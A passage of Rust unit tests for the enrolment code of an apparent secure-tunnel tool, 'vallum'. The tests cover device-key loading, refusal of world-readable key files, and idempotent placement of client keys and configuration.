        assert!(!plausible_endpoint(""));
        assert!(!plausible_endpoint("two words"));
    }

    #[test]
    fn guidance_names_both_roles_without_running_anything() {
        let _env = env_lock();
        // The non-interactive path must not prompt or mutate; it only explains.
        guidance().unwrap();
    }

    /// ADR-0047 §3: a pinned invite is redeemed with the key the device
    /// generated before enrolment. `join_identity` must present THAT key —
    /// a fresh draw would carry a different seed and the responder would
    /// refuse the pin.
    #[test]
    fn join_identity_presents_the_named_key_not_a_fresh_one() {
        let _env = env_lock();
        let dir = std::env::temp_dir().join(format!("vallum-join-id-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let secret = crate::keys::new_secret(3, false, [42u8; 32]);
        let key_path = dir.join("device.key");
        crate::keys::save_secret(&key_path, &secret).unwrap();

        let (loaded, line) = join_identity(Some(&key_path), false, "tri-hybrid").unwrap();
        assert_eq!(
            loaded.seed, secret.seed,
            "the named key's seed, not a fresh draw"
        );
        assert!(
            line.starts_with("vallum1:0003:"),
            "canonical suite-3 line: {line}"
        );
        let (suite, _identity) = crate::keys::decode_public(&line).unwrap();
        assert_eq!(suite, 3);
        let (_, again) = join_identity(Some(&key_path), false, "tri-hybrid").unwrap();
        assert_eq!(line, again, "the same file always presents the same line");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn join_identity_without_a_key_generates_a_usable_one() {
        let _env = env_lock();
        let (secret, line) = join_identity(None, false, "tri-hybrid").unwrap();
        assert_eq!(secret.suite, 3);
        crate::keys::decode_public(&line).unwrap();
    }

    #[test]
    fn join_identity_refuses_a_world_readable_key_unless_allowed() {
        let _env = env_lock();
        use std::os::unix::fs::PermissionsExt;
        let dir = std::env::temp_dir().join(format!("vallum-join-perm-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let secret = crate::keys::new_secret(3, false, [7u8; 32]);
        let key_path = dir.join("device.key");
        crate::keys::save_secret(&key_path, &secret).unwrap();
        std::fs::set_permissions(&key_path, std::fs::Permissions::from_mode(0o644)).unwrap();
        assert!(join_identity(Some(&key_path), false, "tri-hybrid").is_err());
        assert!(join_identity(Some(&key_path), true, "tri-hybrid").is_ok());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn join_identity_names_a_missing_key_file() {
        let _env = env_lock();
        let missing = std::env::temp_dir().join("vallum-join-absent-xyz.key");
        let _ = std::fs::remove_file(&missing);
        assert!(join_identity(Some(&missing), false, "tri-hybrid").is_err());
    }

    /// `join --key` may name a key already at its destination: placing the
    /// identical key again must be a no-op, a different one must refuse.
    /// The rationale lives at `place_config_in`'s key-placement comment.
    #[test]
    fn placing_a_key_already_at_its_destination_is_a_no_op() {
        let _env = env_lock();
        let dir = std::env::temp_dir().join(format!("vallum-place-idem-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        // The answer shape is the real one: enrolment replies are rendered by
        // `client_config`, and R1's extraction refuses anything else.
        let server_text = crate::commands::peer::client_config(
            "u0009-redeem-t",
            &["10.99.90.7/32".to_owned()],
            &[],
            "vallum1:0003:00:-",
            "198.51.100.10:51921",
            &[],
            None,
            None,
            None,
            None,
        );
        let server_text = server_text.as_str();
        let secret = crate::keys::new_secret(3, false, [9u8; 32]);
        place_config_in(
            "desk-client",
            server_text,
            &secret,
            "10.99.90.7/32",
            "198.51.100.10:51921",
            None,
            &dir,
        )
        .unwrap();
        let key_before = std::fs::read(dir.join("desk-client.key")).unwrap();
        place_config_in(
            "desk-client",
            server_text,
            &secret,
            "10.99.90.7/32",
            "198.51.100.10:51921",
            None,
            &dir,
        )
        .unwrap();
        assert_eq!(
            std::fs::read(dir.join("desk-client.key")).unwrap(),
            key_before
        );
        let other = crate::keys::new_secret(3, false, [10u8; 32]);
        assert!(
            place_config_in(
                "desk-client",
                server_text,
                &other,
                "10.99.90.7/32",
                "198.51.100.10:51921",
                None,
                &dir,
            )
            .is_err(),
            "a different key at the destination must still be refused"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }
}
